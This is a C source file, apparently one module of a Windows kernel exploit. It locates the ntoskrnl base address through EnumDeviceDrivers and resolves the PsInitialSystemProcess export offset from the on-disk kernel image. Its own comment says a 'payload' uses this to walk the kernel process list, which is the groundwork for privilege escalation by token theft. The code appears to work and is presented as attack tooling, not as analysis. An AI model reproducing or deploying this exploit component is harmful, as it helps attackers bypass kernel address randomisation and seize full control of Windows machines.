/*
 * ntkrnldata.c — locate the running kernel and one key export offset.
 *
 * The payload bootstraps the process list through PsInitialSystemProcess
 * instead of hardcoding EPROCESS field offsets (they move between builds).
 * The kernel base comes from EnumDeviceDrivers; the export RVA comes from
 * the on-disk image's export directory.
 */
#include <windows.h>
#include <psapi.h>
#include <stdio.h>
#include <string.h>
#include "ntkrnldata.h"

static int read_file(LPCWSTR path, unsigned char** buf, DWORD* len) {
    HANDLE h = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ, NULL,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return -1;
    DWORD sz = GetFileSize(h, NULL);
    if (sz == INVALID_FILE_SIZE || sz < 0x400) { CloseHandle(h); return -1; }
    unsigned char* p = (unsigned char*)HeapAlloc(GetProcessHeap(), 0, sz);
    if (!p) { CloseHandle(h); return -1; }
    DWORD got = 0;
    if (!ReadFile(h, p, sz, &got, NULL) || got != sz) {
        HeapFree(GetProcessHeap(), 0, p);
        CloseHandle(h);
        return -1;
    }
    CloseHandle(h);
    *buf = p;
    *len = sz;
    return 0;
}

static DWORD rva_to_file_offset(const IMAGE_NT_HEADERS* nt, DWORD rva, DWORD image_len) {
    const IMAGE_SECTION_HEADER* sec = IMAGE_FIRST_SECTION(nt);
    for (unsigned i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        DWORD span = max(sec[i].Misc.VirtualSize, sec[i].SizeOfRawData);
        if (rva >= sec[i].VirtualAddress && rva < sec[i].VirtualAddress + span) {
            DWORD off = sec[i].PointerToRawData + (rva - sec[i].VirtualAddress);
            return off < image_len ? off : 0;
        }
    }
    return rva < image_len ? rva : 0;
}

static int export_rva_by_name(const unsigned char* image, DWORD image_len,
                              const char* name, uint32_t* rva_out) {
    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)image;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return -1;
    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(image + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE ||
        nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC)
        return -1;
    DWORD exp_rva = nt->OptionalHeader.
        DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    DWORD exp_size = nt->OptionalHeader.
        DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].Size;
    if (!exp_rva || !exp_size) return -1;
    DWORD exp_off = rva_to_file_offset(nt, exp_rva, image_len);
    if (!exp_off || exp_off + sizeof(IMAGE_EXPORT_DIRECTORY) > image_len) return -1;
    IMAGE_EXPORT_DIRECTORY* exp =
        (IMAGE_EXPORT_DIRECTORY*)(image + exp_off);
    DWORD names_off = rva_to_file_offset(nt, exp->AddressOfNames, image_len);
    DWORD ords_off  = rva_to_file_offset(nt, exp->AddressOfNameOrdinals, image_len);
    DWORD funcs_off = rva_to_file_offset(nt, exp->AddressOfFunctions, image_len);
    if (!names_off || !ords_off || !funcs_off) return -1;
    DWORD* names = (DWORD*)(image + names_off);
    WORD*  ords  = (WORD*)(image + ords_off);
    DWORD* funcs = (DWORD*)(image + funcs_off);
    for (DWORD i = 0; i < exp->NumberOfNames; i++) {
        DWORD n_off = rva_to_file_offset(nt, names[i], image_len);
        if (!n_off) continue;
        const char* n = (const char*)(image + n_off);
        if (strcmp(n, name) == 0) {
            DWORD fn = funcs[ords[i]];
            if (fn >= exp_rva && fn < exp_rva + exp_size) return -1; /* forwarded */
            *rva_out = fn;
            return 0;
        }
    }
    return -1;
}

int robrun_resolve_ntdata(robrun_ntdata* out) {
    memset(out, 0, sizeof(*out));

    /* kernel base via the loaded-driver list */
    LPVOID drivers[1024];
    DWORD needed = 0;
    if (!EnumDeviceDrivers(drivers, sizeof(drivers), &needed)) {
        printf("[ntdata] EnumDeviceDrivers failed (err=%lu)\n", GetLastError());
        return 1;
    }
    unsigned count = needed / sizeof(drivers[0]);
    if (count == 0) {
        printf("[ntdata] no drivers?\n");
        return 1;
    }
    /* ntoskrnl is conventionally the first entry */
    out->kernel_base = (uint64_t)(uintptr_t)drivers[0];

    wchar_t kpath[MAX_PATH + 2] = L"C:\\Windows\\System32\\ntoskrnl.exe";
    /* verify by asking for the first driver's image path */
    wchar_t path0[MAX_PATH + 2] = L"";
    if (GetDeviceDriverBaseNameW(drivers[0], path0, MAX_PATH) &&
        _wcsicmp(path0, L"ntoskrnl.exe") != 0) {
        /* fall back: search the list for ntoskrnl */
        for (unsigned i = 1; i < count; i++) {
            if (GetDeviceDriverBaseNameW(drivers[i], path0, MAX_PATH) &&
                _wcsicmp(path0, L"ntoskrnl.exe") == 0) {
                out->kernel_base = (uint64_t)(uintptr_t)drivers[i];
                break;
            }
        }
    }
    printf("[ntdata] ntoskrnl base 0x%llX\n",
           (unsigned long long)out->kernel_base);

    unsigned char* image = NULL;
    DWORD len = 0;
    if (read_file(kpath, &image, &len) != 0) {
        printf("[ntdata] cannot read ntoskrnl.exe\n");
        return 1;
    }
    int rc = export_rva_by_name(image, len, "PsInitialSystemProcess",
                                &out->psi_rva);
    HeapFree(GetProcessHeap(), 0, image);
    if (rc != 0) {
        printf("[ntdata] PsInitialSystemProcess not found in exports\n");
        return 1;
    }
    printf("[ntdata] PsInitialSystemProcess RVA 0x%X\n", out->psi_rva);
    return 0;
}
